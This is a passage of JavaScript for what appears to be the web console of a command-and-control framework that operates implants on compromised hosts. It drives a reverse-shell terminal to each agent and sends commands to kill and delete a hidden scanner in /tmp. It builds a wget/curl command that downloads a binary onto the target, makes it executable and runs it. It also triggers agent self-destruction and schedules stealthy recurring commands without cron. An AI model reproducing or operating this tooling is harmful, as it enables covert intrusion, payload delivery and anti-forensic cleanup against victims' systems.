    sec(`📥 Downloaded Files <span class="rpt-badge">${d.downloaded_files?.length||0} files</span>`, dlHtml),
    sec("📝 Operator Notes", notesHtml),
  ].join("") + `<div style="color:var(--text-muted);font-size:11px;margin-top:16px">Generated: ${esc(d.generated_at)}</div>`;
}

async function downloadReport(e) {
  e.preventDefault();
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  window.location = `/api/report/${S.selectedAgent.id}?fmt=md`;
}

// ── WS Shell ────────────────────────────────────────────────────────────────

const WSSHELL = {
    term: null,         // xterm.js Terminal instance
    ws: null,           // WebSocket to controller
    fitAddon: null,
    pollTimer: null,
    statusTimer: null,
    connected: false,
    boundAgent: null,   // agent owning the reverse-shell session — disconnect on agent switch, so the terminal always belongs to the selected agent
    expectOpen: false,  // attach xterm only after "Trigger connect"; never auto-connect from a stale bound
    _disconnectCount: 0,
    _resizeObs: null,
    _listenersAttached: false,
};

// MAGIC_FLAG for resize: matches cliws [0x37, 0x37]
const WSSHELL_MAGIC = new Uint8Array([0x37, 0x37]);

function _wsshellUpdateAgentIndicator() {
    const a = S.selectedAgent;
    const el = document.getElementById("wsshell-agent-indicator");
    if (el) el.textContent = a ? `🎯 ${a.hostname || '?'} (${a.privilege || 'user'})` : "";
}

function _wsshellSetStatus(label, color) {
    const badge = document.getElementById("wsshell-status-badge");
    if (badge) { badge.textContent = label; badge.style.color = color || "var(--text-2)"; }
}

// ── WS Shell toolbar helpers ─────────────────────────────────────────────────

function _wsshellUpdateToolbar(backendActive, connected, waiting) {
    const startBtn   = document.getElementById("wsshell-start-btn");
    const stopBtn    = document.getElementById("wsshell-stop-btn");
    const connectBtn = document.getElementById("wsshell-connect-btn");
    const closeBtn   = document.getElementById("wsshell-close-btn");
    if (startBtn)    startBtn.style.display   = (!connected && !waiting) ? "inline-flex" : "none";
    if (stopBtn)     stopBtn.style.display    = backendActive ? "inline-flex" : "none";
    // cliws pairs once: "Start the target-side callback" is allowed outside a session and rebuilds the bridge first
    if (connectBtn)  connectBtn.style.display = (!connected && !waiting) ? "inline-flex" : "none";
    if (closeBtn)    closeBtn.style.display   = connected ? "inline-flex" : "none";
}

function _wsshellUpdateTmuxBar(tmuxSession, attachCmd) {
    const bar = document.getElementById("wsshell-tmux-bar");
    if (!bar) return;
    if (tmuxSession && attachCmd) {
        document.getElementById("wsshell-tmux-name").textContent   = tmuxSession;
        document.getElementById("wsshell-tmux-attach").textContent = attachCmd;
        bar.style.display = "flex";
    } else {
        bar.style.display = "none";
    }
}

// ── WS Shell actions ─────────────────────────────────────────────────────────

async function wsshellStartBackend() {
    const ip   = (document.getElementById("wsshell-ip")?.value   || "").trim();
    const port = (document.getElementById("wsshell-port")?.value || "7337").trim();
    if (!ip) { toast("Enter the controller IP", "error"); return; }

    try {
        await fetch("/api/settings", {
            method: "POST", headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ wspty_host: ip, wspty_port: port }),
        }).catch(() => {});

        const r = await fetch("/api/wsshell/start", {
            method: "POST", headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ controller_ip: ip, controller_port: port }),
        });
        const d = await r.json();
        if (d.error) { toast("Start failed: " + d.error, "error"); return; }

        toast(`cliws started (port ${d.port})`, "success");
        _wsshellSetStatus("● Running", "#2ecc71");
        _wsshellUpdateToolbar(true, false, false);
        _wsshellUpdateTmuxBar(d.tmux_session, d.attach_cmd);
    } catch (e) {
        toast("Start failed: " + (e.message || "network error"), "error");
    }
}

async function wsshellStopBackend() {
    const agentId = S.selectedAgent?.id || "";
    await fetch("/api/wsshell/stop", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: agentId }),
    }).catch(() => {});
    toast("cliws stopped", "info");
    _wsshellOnStopped();
}

async function wsshellSaveConfig() {
    const ip   = (document.getElementById("wsshell-ip")?.value   || "").trim();
    const port = (document.getElementById("wsshell-port")?.value || "7337").trim();
    const payload = {};
    if (ip) payload.wspty_host = ip;
    if (port) payload.wspty_port = port;
    const r = await fetch("/api/settings", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
    });
    if (!r.ok) { toast("Failed to save the WS Shell config", "error"); return; }
    toast("WS Shell config saved", "success");
    wsshellRefreshStatus();
}

function _wsshellBoundMatches(d) {
  if (!S.selectedAgent) return false;
  const bound = (d && d.bound_agent_id) || WSSHELL.boundAgent;
  if (!bound) return true; // orphan session hydrated after a restart: allow re-attaching
  if (S.selectedAgent.id === bound) return true;
  const sibs = new Set([
    ...(S.selectedAgent.sibling_ids || []),
    ...((d && d.bound_sibling_ids) || []),
  ]);
  return sibs.has(bound) || sibs.has(S.selectedAgent.id);
}

async function wsshellRefreshStatus() {
    try {
        const r = await fetch("/api/wsshell/status");
        const d = await r.json();
        if (d.bound_agent_id) WSSHELL.boundAgent = d.bound_agent_id;
        if (d.active) {
            const mine = !d.bound_agent_id || _wsshellBoundMatches(d);
            _wsshellSetStatus(
              WSSHELL.connected ? "● Connected"
                : (mine ? "● Running" : "● Running (bound to another agent)"),
              WSSHELL.connected ? "#2ecc71" : "#2ecc71");
            _wsshellUpdateToolbar(true, WSSHELL.connected, false);
            _wsshellUpdateTmuxBar(d.tmux_session, d.attach_cmd);
        } else {
            _wsshellSetStatus("● Stopped", "var(--text-2)");
            _wsshellUpdateToolbar(false, false, false);
            _wsshellUpdateTmuxBar(null, null);
        }
    } catch (_) {}
}

async function wsshellConnect() {
    if (!S.selectedAgent) { toast("Select an Agent first", "error"); return; }
    if (!(await _wsshellHydrateConfig())) {
        toast("Enter the controller IP", "error"); return;
    }
    const ip   = (document.getElementById("wsshell-ip")?.value   || "").trim();
    const port = (document.getElementById("wsshell-port")?.value || "7337").trim();
    if (!ip) { toast("Enter the controller IP", "error"); return; }

    try {
        const r = await fetch("/api/wsshell/connect", {
            method: "POST", headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                agent_id: S.selectedAgent.id,
                controller_ip: ip,
                controller_port: port,
            }),
        });
        const d = await r.json();
        if (d.error) { toast("Connection failed: " + d.error, "error"); return; }

        WSSHELL.boundAgent = S.selectedAgent.id;
        WSSHELL.expectOpen = true;
        const waitText = document.getElementById("wsshell-waiting-text");
        if (waitText) waitText.textContent = `Waiting for ${agentTag()} to call back…`;
        toast(`Bridge rebuilt and the callback was issued to ${agentTag()}; waiting for the connection…`, "success");
        _wsshellSetStatus("● Awaiting connection", "#f39c12");
        _wsshellUpdateToolbar(true, false, true);
        if (d.tmux_session) _wsshellUpdateTmuxBar(d.tmux_session, d.attach_cmd);
        document.getElementById("wsshell-waiting").style.display = "flex";
        document.getElementById("wsshell-term-wrap").style.display = "none";
        _wsshellStartPoll();
    } catch (e) {
        toast("Connection failed: " + (e.message || "network error"), "error");
    }
}

function _wsshellStartPoll() {
    if (WSSHELL.pollTimer) clearInterval(WSSHELL.pollTimer);
    WSSHELL.pollTimer = setInterval(_wsshellPollStatus, 3000);
}

async function _wsshellPollStatus() {
    try {
        const r = await fetch("/api/wsshell/status");
        const d = await r.json();
        if (d.active) {
            WSSHELL._disconnectCount = 0;
            if (d.bound_agent_id) WSSHELL.boundAgent = d.bound_agent_id;
            if (WSSHELL.expectOpen && !WSSHELL.connected && S.selectedAgent && _wsshellBoundMatches(d)) {
                _wsshellOpenTerminal();
            }
        } else if (WSSHELL.connected) {
            // Backend stopped while terminal was active — debounce 3 polls
            WSSHELL._disconnectCount = (WSSHELL._disconnectCount || 0) + 1;
            if (WSSHELL._disconnectCount >= 3) {
                _wsshellOnStopped();
            }
        } else {
            // Backend stopped while still waiting for agent to connect
            // (e.g. port conflict not caught by startup check, or cliws crash)
            _wsshellOnStopped();
        }
    } catch (_) {}
}

function _wsshellOpenTerminal() {
    if (!S.selectedAgent) return;
    // Guard: prevent double-call (poll fires every 3s; async xterm load can cause re-entry)
    if (WSSHELL.connected) return;

    // Ensure xterm.js is loaded before creating Terminal instance
    if (!_xtermReady) {
        _loadXterm().then(() => _wsshellOpenTerminal()).catch(e => {
            document.getElementById("wsshell-waiting").innerHTML =
                `<div style="color:#e74c3c;font-size:13px">❌ Failed to load the terminal library: ${e.message}</div>`;
        });
        return;
    }

    clearInterval(WSSHELL.pollTimer);
    WSSHELL.connected = true;
    _wsshellSetStatus("● Connected", "#2ecc71");
    _wsshellUpdateToolbar(true, true, false);   // show ✖Disconnect, hide ⚡Trigger connect

    document.getElementById("wsshell-waiting").style.display = "none";
    document.getElementById("wsshell-term-wrap").style.display = "flex";

    // Initialize xterm.js if not yet done
    const container = document.getElementById("wsshell-term");
    if (!WSSHELL.term) {
        const term = new Terminal({
            cursorBlink: true,
            convertEol:  true,
            fontFamily:  "JetBrains Mono, Fira Code, Cascadia Code, Consolas, monospace",
            fontSize: 14,
            scrollback: 5000,
            theme: {
                background: "#000000", foreground: "#e0e0e0", cursor: "#ffffff",
                black: "#1e1e1e",    brightBlack:   "#6b6b6b",
                red:   "#e06c75",    brightRed:     "#ff7f7f",
                green: "#98c379",    brightGreen:   "#b3e89b",
                yellow:"#e5c07b",    brightYellow:  "#ffd787",
                blue:  "#61afef",    brightBlue:    "#82cfff",
                magenta:"#c678dd",   brightMagenta: "#e5a0ff",
                cyan:  "#56b6c2",    brightCyan:    "#88d8e6",
                white: "#abb2bf",    brightWhite:   "#ffffff",
            },
        });
        WSSHELL.fitAddon = new FitAddon.FitAddon();
        term.loadAddon(WSSHELL.fitAddon);
        term.open(container);
        requestAnimationFrame(() => { try { WSSHELL.fitAddon.fit(); } catch {} });
        WSSHELL.term = term;
    } else {
        WSSHELL.term.clear();
    }

    const term = WSSHELL.term;

    // Connect browser WS to cliws proxy (Python relays to cliws)
    const proto = location.protocol === "https:" ? "wss:" : "ws:";
    const wsUrl = `${proto}//${location.host}/wsshell/ws/${S.selectedAgent.id}`;
    const ws = new WebSocket(wsUrl);
    ws.binaryType = "arraybuffer";
    WSSHELL.ws = ws;

    ws.onopen = () => { _wsshellSendResize(); };

    ws.onmessage = (evt) => {
        if (evt.data instanceof ArrayBuffer) {
            term.write(new Uint8Array(evt.data));
        } else {
            term.write(evt.data);
        }
    };

    ws.onclose = () => { if (WSSHELL.connected) _wsshellOnAgentDisconnect(); };
    ws.onerror = () => { _wsshellSetStatus("● Connection error", "#e74c3c"); };

    // Keyboard input → WS → agent PTY
    term.onData(data => {
        if (ws.readyState === WebSocket.OPEN) {
            ws.send(new TextEncoder().encode(data));
        }
    });

    // Window resize → send TIOCSWINSZ magic packet
    term.onResize(({ cols, rows }) => { _wsshellSendResizeExact(rows, cols); });

    // ResizeObserver for container size changes
    if (!WSSHELL._resizeObs) {
        WSSHELL._resizeObs = new ResizeObserver(() => {
            if (WSSHELL.fitAddon && WSSHELL.connected) {
                try { WSSHELL.fitAddon.fit(); } catch {}
            }
        });
        WSSHELL._resizeObs.observe(container);
    }

    // ── Clipboard helpers (HTTP-safe, mirrors Shell tab) ────────────────────
    function _wsCopy(text) {
        if (!text) return;
        if (navigator.clipboard && window.isSecureContext) {
            navigator.clipboard.writeText(text).catch(() => _wsCopyFallback(text));
        } else {
            _wsCopyFallback(text);
        }
    }
    function _wsCopyFallback(text) {
        const ta = document.createElement("textarea");
        ta.value = text;
        ta.style.cssText = "position:fixed;top:-9999px;left:-9999px;opacity:0";
        document.body.appendChild(ta);
        ta.focus(); ta.select();
        try { document.execCommand("copy"); } catch {}
        document.body.removeChild(ta);
        toast("Copied", "success");
    }

    // Floating paste box for HTTP context (no navigator.clipboard.readText)
    function _wsShowPasteBox() {
        let box = document.getElementById("wsshell-paste-box");
        if (box) { box.focus(); return; }
        box = document.createElement("textarea");
        box.id = "wsshell-paste-box";
        box.placeholder = "Paste here (Ctrl+V), then Enter to send / Esc to cancel";
        box.rows = 3;
        box.style.cssText = [
            "position:fixed","bottom:120px","right:24px",
            "width:340px","padding:8px 10px",
            "background:#1e1e1e","color:#e0e0e0",
            "border:1px solid #555","border-radius:6px",
            "font-size:13px","z-index:9999",
            "resize:none","outline:none",
            "box-shadow:0 4px 18px rgba(0,0,0,.5)",
        ].join(";");
        document.body.appendChild(box);
        box.focus();
        const _close = () => { try { document.body.removeChild(box); } catch {} term.focus(); };
        box.addEventListener("keydown", ev => {
            if (ev.key === "Enter" && !ev.shiftKey) {
                ev.preventDefault();
                const t = box.value;
                _close();
                if (t) term.paste(t);
            } else if (ev.key === "Escape") {
                _close();
            }
        });
        box.addEventListener("blur", () => setTimeout(() => {
            if (document.activeElement !== box) _close();
        }, 200));
    }
    function _wsDoPaste() {
        if (navigator.clipboard && window.isSecureContext) {
            navigator.clipboard.readText().then(t => { if (t) term.paste(t); }).catch(_wsShowPasteBox);
        } else {
            _wsShowPasteBox();
        }
    }

    // Intercept native paste on xterm's textarea (Ctrl+V in HTTP context)
    const _pasteTarget = term.textarea || term.element;
    _pasteTarget.addEventListener("paste", e => {
        e.preventDefault(); e.stopPropagation();
        const text = (e.clipboardData || window.clipboardData).getData("text/plain");
        if (text) term.paste(text);
    }, true);

    // Keyboard shortcuts: Ctrl+Shift+C copy, Ctrl+Shift+V paste
    term.attachCustomKeyEventHandler(e => {
        if (e.type !== "keydown") return true;
        if (e.ctrlKey && e.shiftKey && e.key === "C") {
            const sel = term.getSelection();
            if (sel) _wsCopy(sel);
            return false;
        }
        if (e.ctrlKey && e.shiftKey && e.key === "V") {
            _wsDoPaste();
            return false;
        }
        return true;
    });

    // Right-click: copy selection if any, else paste
    // Guard: only attach once per terminal instance
    if (!WSSHELL._listenersAttached) {
        WSSHELL._listenersAttached = true;
        container.addEventListener("contextmenu", e => {
            e.preventDefault();
            const sel = term.getSelection();
            if (sel) { _wsCopy(sel); } else { _wsDoPaste(); }
        });
    }

    // Keep polling status so we detect agent disconnect
    WSSHELL.statusTimer = setInterval(_wsshellPollStatus, 5000);
}

function _wsshellSendResize() {
    if (!WSSHELL.fitAddon || !WSSHELL.ws) return;
    WSSHELL.fitAddon.fit();
    const dims = WSSHELL.fitAddon.proposeDimensions();
    if (dims) _wsshellSendResizeExact(dims.rows, dims.cols);
}

function _wsshellSendResizeExact(rows, cols) {
    if (!WSSHELL.ws || WSSHELL.ws.readyState !== WebSocket.OPEN) return;
    const pkt = new Uint8Array(6);
    pkt[0] = 0x37; pkt[1] = 0x37;          // MAGIC_FLAG
    pkt[2] = (rows >> 8) & 0xFF; pkt[3] = rows & 0xFF;
    pkt[4] = (cols >> 8) & 0xFF; pkt[5] = cols & 0xFF;
    WSSHELL.ws.send(pkt);
}

function _wsshellOnAgentDisconnect() {
    // Agent WS closed but cliws backend may still be running
    WSSHELL.connected = false;
    WSSHELL.expectOpen = false;
    WSSHELL._disconnectCount = 0;
    clearInterval(WSSHELL.statusTimer);
    WSSHELL.statusTimer = null;
    if (WSSHELL.ws) { WSSHELL.ws.close(); WSSHELL.ws = null; }
    document.getElementById("wsshell-term-wrap").style.display = "none";
    document.getElementById("wsshell-waiting").style.display   = "none";
    const viewer = document.getElementById("wsshell-session-viewer");
    if (viewer) viewer.style.display = "none";
    const backBtn = document.getElementById("wsshell-back-btn");
    if (backBtn) backBtn.style.display = "none";
    if (WSSHELL.term) {
        WSSHELL.term.writeln("\r\n\x1b[33m[WS Shell: disconnected]\x1b[0m");
    }
    wsshellLoadHistorySessions();
    // Refresh backend status — cliws may still be running, ready for next agent
    wsshellRefreshStatus();
    clearInterval(WSSHELL.pollTimer);
    WSSHELL.pollTimer = null;
}

function _wsshellOnStopped() {
    // cliws backend itself has stopped
    _wsshellOnAgentDisconnect();
    _wsshellSetStatus("● Stopped", "var(--text-2)");
    _wsshellUpdateToolbar(false, false, false);
    _wsshellUpdateTmuxBar(null, null);
}

async function wsshellClose() {
    if (!S.selectedAgent) return;
    await fetch("/api/wsshell/disconnect", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: S.selectedAgent.id }),
    }).catch(() => {});
    _wsshellOnAgentDisconnect();
    toast("Agent disconnected; cliws is still running", "success");
}

async function wsshellForceClose() {
    const agentId = S.selectedAgent?.id || "";
    await fetch("/api/wsshell/disconnect", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent_id: agentId }),
    }).catch(() => {});
    _wsshellOnAgentDisconnect();
}

async function wsshellLoadHistorySessions() {
    if (!S.selectedAgent) return;
    try {
        const r = await fetch(`/api/wspty/sessions/${S.selectedAgent.id}`);
        const rows = await r.json();
        const sel = document.getElementById("wsshell-sessions");
        if (!sel) return;
        sel.innerHTML = '<option value="">-- select a session to view its record --</option>';
        for (const s of rows) {
            const opt = document.createElement("option");
            opt.value = s.session_id;
            const dt = s.started_at?.substring(0, 16).replace("T", " ") || "?";
            const end = s.ended_at?.substring(11, 16) || "in progress";
            opt.textContent = `${dt} → ${end} (${Math.round((s.bytes||0)/1024)}KB)`;
            sel.appendChild(opt);
        }
        document.getElementById("wsshell-history-bar").style.display =
            rows.length ? "flex" : "none";
    } catch (_) {}
}

async function wsshellLoadSession(sessionId) {
    const viewer = document.getElementById("wsshell-session-viewer");
    const backBtn = document.getElementById("wsshell-back-btn");
    if (!viewer) return;
    if (!sessionId) {
        viewer.style.display = "none";
        if (backBtn) backBtn.style.display = "none";
        return;
    }
    try {
        const r = await fetch(`/api/wspty/session/${sessionId}?agent_id=${encodeURIComponent(S.selectedAgent?.id || "")}`);
        const d = await r.json();
        // The raw PTY stream carries escape sequences (e.g. bracketed-paste ESC[?2004h/l) —
        // they render as garbage in a plain-text viewer and pollute AI agent reads, so strip them uniformly.
        const ESC = String.fromCharCode(27);
        const clean = (d.content || "(empty)")
            .split(ESC + "[?2004h").join("")          // bracketed paste on
            .split(ESC + "[?2004l").join("")          // bracketed paste off
            .replace(new RegExp(ESC + "\\[[0-9;?]*[a-zA-Z]", "g"), "")  // CSI
            .replace(new RegExp(ESC + "\\][^\\x07]*\\x07", "g"), "")    // OSC title
            .replace(new RegExp(ESC + "[=>NOR]", "g"), "")              // key modes
            .replace(/\r(?!\n)/g, "");                                  // bare CR
        viewer.textContent = clean;
        // Show viewer BELOW the live terminal — never hide the terminal
        viewer.style.display = "block";
        if (backBtn) backBtn.style.display = "inline-flex";
        // Scroll to bottom of history
        viewer.scrollTop = viewer.scrollHeight;
    } catch (_) {}
}

// Close the history viewer and return focus to live terminal
function wsshellBackToLive() {
    const viewer = document.getElementById("wsshell-session-viewer");
    const backBtn = document.getElementById("wsshell-back-btn");
    const sel = document.getElementById("wsshell-sessions");
    if (viewer) viewer.style.display = "none";
    if (backBtn) backBtn.style.display = "none";
    if (sel) sel.value = "";
    // Re-focus xterm if connected
    if (WSSHELL.term && WSSHELL.connected) WSSHELL.term.focus();
}

async function _wsshellHydrateConfig() {
    const ipEl = document.getElementById("wsshell-ip");
    const portEl = document.getElementById("wsshell-port");
    if (ipEl && ipEl.value.trim()) return true;
    try {
        const [st, se] = await Promise.all([
            fetch("/api/wsshell/status").then(r => r.json()).catch(() => ({})),
            fetch("/api/settings").then(r => r.json()).catch(() => ({})),
        ]);
        const ip = String(st.ctrl_ip || se.wspty_host || "").trim();
        const port = String(st.port || se.wspty_port || "").trim();
        if (ipEl && ip) ipEl.value = ip;
        if (portEl && port) portEl.value = port;
    } catch (_) {}
    return !!(ipEl && ipEl.value.trim());
}

// Called when WS Shell tab becomes active
function _wsshellOnTabActive() {
    _wsshellUpdateAgentIndicator();
    wsshellLoadHistorySessions();
    _loadXterm().catch(e => console.warn("xterm preload failed:", e));
    wsshellRefreshStatus();
    _wsshellHydrateConfig();
    // Attach xterm only right after the user clicks "Trigger connect". cliws `-b` pairs once, so
    // auto-opening from a stale bound connects but yields no data.
    if (WSSHELL.expectOpen && !WSSHELL.connected) {
        _wsshellStartPoll();
    }
}

// ── Target-side trace cleanup (over the encrypted command channel, no live WS Shell needed) ──
// Runs through Agent polling and takes effect in about 15–30s; the result echoes in the terminal.

const SWEEP_CMDS = {
    // fscan is a separately downloaded binary (/tmp/.san) — kill the process and delete the file
    scan:   "pkill -f '/tmp/.san' 2>/dev/null; sleep 1; rm -f /tmp/.san; echo '[scan] cleaned'",
    // The tunnel target is a built-in Agent node (memory only, no files) — send a graceful stop;
    // the old pkill /tmp/.netd is a dead command from the Go stowaway era and is deprecated
    tunnel: "tunnel:close",
};

function agentSweep(type) {
    if (!S.selectedAgent) { toast("Select an agent on the left first", "error"); return; }
    const cmd = SWEEP_CMDS[type];
    if (!cmd) return;
    const labels = { scan: "fscan scanner (/tmp/.san — kill the process and delete the file)", tunnel: "built-in tunnel node (stops gracefully, no files to clean)" };
    if (!confirm(`Clean up ${labels[type]} on ${agentTag()}?\n\nSent over the encrypted command channel; it takes effect in about 15–30s and the result appears in the terminal.`)) return;
    sendRaw(cmd).then(d => {
        if (!d || !d.ok) toast("Failed to send the cleanup command: " + (d && d.error || ""), "error");
        else toast(`Cleanup command sent to ${agentTag()} · ${labels[type]}`, "success");
    }).catch(e => toast("Failed to send the cleanup command: " + (e.message || ""), "error"));
}

function _upgStatus(msg, color) {
  const el = document.getElementById("upg-status");
  if (el) { el.textContent = msg; el.style.color = color || "var(--text-2)"; }
}

async function upgDownloadAndUpgrade() {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  const url      = (document.getElementById("upg-url")?.value || "").trim();
  const savePath = (document.getElementById("upg-dest-path")?.value || "/tmp/.agent_upg").trim();
  if (!url) { toast("Enter the URL of the new binary", "error"); return; }
  if (!url.startsWith("http://") && !url.startsWith("https://")) {
    toast("The URL must start with http:// or https://", "error"); return;
  }

  // Persist values silently
  fetch("/api/settings", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ upgrade_url: url, upgrade_dest: savePath })
  }).catch(() => {});

  const agentId = S.selectedAgent.id;

  // Step 1: Download the binary on the agent using wget/curl fallback
  // Using -f (fail on HTTP error), -s (silent), -S (show errors), -o (output path)
  // Single-quoted URL and path to handle special characters
  const dlCmd = `wget -qO '${savePath}' '${url}' 2>/dev/null || curl -fsSo '${savePath}' '${url}' 2>/dev/null; [ -s '${savePath}' ] && echo __DL_OK__ || echo __DL_FAIL__`;

  _upgStatus("⏳ Step 1/3: sending the download command…", "var(--text-2)");
  const r1 = await fetch("/api/command", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: agentId, command: dlCmd })
  });
  const d1 = await r1.json();
  if (!r1.ok || d1.error) { _upgStatus("Failed to send the command: " + (d1.error || r1.status), "#e74c3c"); return; }

  const cmdId = d1.command_id;
  _upgStatus("⏳ Step 1/3: waiting for the agent to download the file (up to 120s)…", "var(--text-2)");

  // Poll for download result
  const dlResult = await _upgPollResponse(agentId, cmdId, 120);
  if (!dlResult) { _upgStatus("❌ Timed out waiting; the agent did not respond (network problem?)", "#e74c3c"); return; }
  if (dlResult.includes("__DL_FAIL__") || !dlResult.includes("__DL_OK__")) {
    _upgStatus("❌ Download failed: " + dlResult.replace(/__DL_(OK|FAIL)__/g,"").trim().substring(0, 100), "#e74c3c"); return;
  }

  // Step 2: chmod +x
  _upgStatus("⏳ Step 2/3: setting the executable permission…", "var(--text-2)");
  const r2 = await fetch("/api/command", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: agentId, command: `chmod +x '${savePath}'` })
  });
  const d2 = await r2.json().catch(() => ({}));
  if (!r2.ok || d2.error) { _upgStatus("Failed to send chmod: " + (d2.error || r2.status), "#e74c3c"); return; }
  if (d2.command_id) {
    const chmodOut = await _upgPollResponse(agentId, d2.command_id, 60, "Step 2/3: waiting for chmod");
    if (chmodOut && /error|fail|permission denied/i.test(chmodOut)) {
      _upgStatus("❌ chmod failed: " + chmodOut.substring(0, 160), "#e74c3c"); return;
    }
  }

  // Step 3: upgrade — wait for the agent echo; do not report success early
  _upgStatus("⏳ Step 3/3: sending the upgrade command…", "var(--text-2)");
  const r3 = await fetch("/api/command", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: agentId, command: `upgrade ${savePath}` })
  });
  const d3 = await r3.json();
  if (!r3.ok || d3.error) { _upgStatus("upgrade command failed: " + (d3.error || r3.status), "#e74c3c"); return; }
  const upgOut = await _upgPollResponse(agentId, d3.command_id, 90, "Step 3/3: waiting for the agent to confirm the upgrade");
  if (!upgOut) {
    _upgStatus("❌ No echo from the upgrade (timed out). Do not assume it worked — check the terminal.", "#e74c3c"); return;
  }
  if (/error|fail|invalid|not found/i.test(upgOut)) {
    _upgStatus("❌ Upgrade failed: " + upgOut.substring(0, 200), "#e74c3c"); return;
  }
  _upgStatus("✅ Agent confirmed the upgrade: " + upgOut.substring(0, 120), "#2ecc71");
  toast("The agent confirmed the upgrade", "success");
}

// Poll messages for a specific command_id response, timeout in seconds
async function _upgPollResponse(agentId, cmdId, timeoutSecs, label) {
  const deadline = Date.now() + timeoutSecs * 1000;
  const title = label || "Step 1/3: waiting for the agent to download the file";
  while (Date.now() < deadline) {
    await new Promise(res => setTimeout(res, 3000));
    try {
      const r = await fetch(`/api/messages/${agentId}`);
      if (!r.ok) continue;
      const d = await r.json();
      const msgs = d.messages || [];
      for (const m of msgs) {
        if (!m.is_command && m.response_to === cmdId) {
          return m.content || "";
        }
      }
    } catch(_) {}
    const elapsed = Math.round((Date.now() - (deadline - timeoutSecs * 1000)) / 1000);
    _upgStatus(`⏳ ${title}… (${elapsed}s)`, "var(--text-2)");
  }
  return null; // timeout
}

async function upgSendManual() {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  const path = (document.getElementById("upg-manual-path")?.value || "").trim();
  if (!path) { toast("Enter the remote file path", "error"); return; }

  // Persist silently
  fetch("/api/settings", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ upgrade_manual_path: path })
  }).catch(() => {});

  const r = await fetch("/api/command", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: S.selectedAgent.id, command: `upgrade ${path}` })
  });
  const d = await r.json();
  if (!r.ok || d.error) { toast("Failed to send: " + (d.error || r.status), "error"); return; }
  _upgStatus("⏳ Waiting for the agent to confirm the manual upgrade…", "var(--text-2)");
  const out = await _upgPollResponse(S.selectedAgent.id, d.command_id, 90, "Manual upgrade: waiting for confirmation");
  if (!out) {
    toast("No echo from the upgrade (timed out); do not assume it worked", "error");
    _upgStatus("❌ No echo from the manual upgrade", "#e74c3c");
    return;
  }
  if (/error|fail|invalid|not found/i.test(out)) {
    toast("Upgrade failed: " + out.substring(0, 160), "error");
    _upgStatus("❌ " + out.substring(0, 160), "#e74c3c");
    return;
  }
  toast("Agent confirmed the upgrade", "success");
  _upgStatus("✅ " + out.substring(0, 120), "#2ecc71");
}

async function upgUninstall() {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  if (!confirm(`Uninstall agent ${S.selectedAgent.hostname} (${S.selectedAgent.id})?\n\nThis cannot be reversed: the agent self-destructs and is removed from the target entirely.`)) return;

  const r = await fetch("/api/command", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: S.selectedAgent.id, command: "uninstall" })
  });
  const d = await r.json();
  if (!r.ok || d.error) { toast("Failed to send: " + (d.error || r.status), "error"); return; }
  toast("Uninstall command sent; the agent will self-destruct", "success");
}

// ── Agent-internal schedule (no crontab on the target) ───────────────────────

function _maybeUpdateSchedulePanel(content) {
  if (!content) return;
  const t = String(content).trim();
  if (!/^(schedule:|schedule #|schedule cleared|Usage: schedule)/.test(t)) return;
  const el = document.getElementById("sch-result");
  if (el) el.textContent = t;
}

function onScheduleTab() {
  _updateAgentIndicators();
  scheduleRefresh();
}

function schedulePreset(n, unit) {
  const iv = document.getElementById("sch-interval");
  const un = document.getElementById("sch-unit");
  if (iv) iv.value = String(n);
  if (un) un.value = unit;
}

function _scheduleIntervalSecs() {
  const n = parseInt(document.getElementById("sch-interval")?.value, 10);
  const unit = document.getElementById("sch-unit")?.value || "s";
  if (!Number.isFinite(n) || n < 1) return 0;
  if (unit === "m") return n * 60;
  if (unit === "h") return n * 3600;
  return n;
}

async function _scheduleSend(cmd) {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return false; }
  const r = await fetch("/api/command", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: S.selectedAgent.id, command: cmd }),
  });
  const d = await r.json().catch(() => ({}));
  if (!r.ok || d.error) {
    toast("Failed to send: " + (d.error || r.status), "error");
    return false;
  }
  toast("Sent; waiting for the Agent echo (usually one polling cycle)", "info");
  return true;
}

async function scheduleAdd() {
  const secs = _scheduleIntervalSecs();
  const cmd = (document.getElementById("sch-cmd")?.value || "").trim();
  if (secs < 10 || secs > 604800) {
    toast("The interval must be between 10 seconds and 7 days", "error");
    return;
  }
  if (!cmd) { toast("Enter the command to run on a schedule", "error"); return; }
  if (/^schedule(\s|$)/i.test(cmd)) {
    toast("Do not wrap schedule around itself", "error");
    return;
  }
  await _scheduleSend(`schedule add ${secs} ${cmd}`);
}

async function scheduleRefresh() {
  const el = document.getElementById("sch-result");
  if (el && !S.selectedAgent) {
    el.textContent = "Select an Agent on the left first.";
    return;
  }
  await _scheduleSend("schedule ls");
}

async function scheduleRm() {
  const id = parseInt(document.getElementById("sch-rm-id")?.value, 10);
  if (!Number.isFinite(id) || id < 1) {
    toast("Enter the task #id to delete first", "error");
    return;
  }
  await _scheduleSend(`schedule rm ${id}`);
}

async function scheduleClear() {
  if (!confirm("Clear every built-in scheduled task on this Agent?")) return;
  await _scheduleSend("schedule clear");
}

async function downloadConsoleBackup() {
  const btn = document.getElementById("btn-console-backup");
  if (btn) btn.disabled = true;
  try {
    const r = await fetch("/api/backup");
    if (!r.ok) {
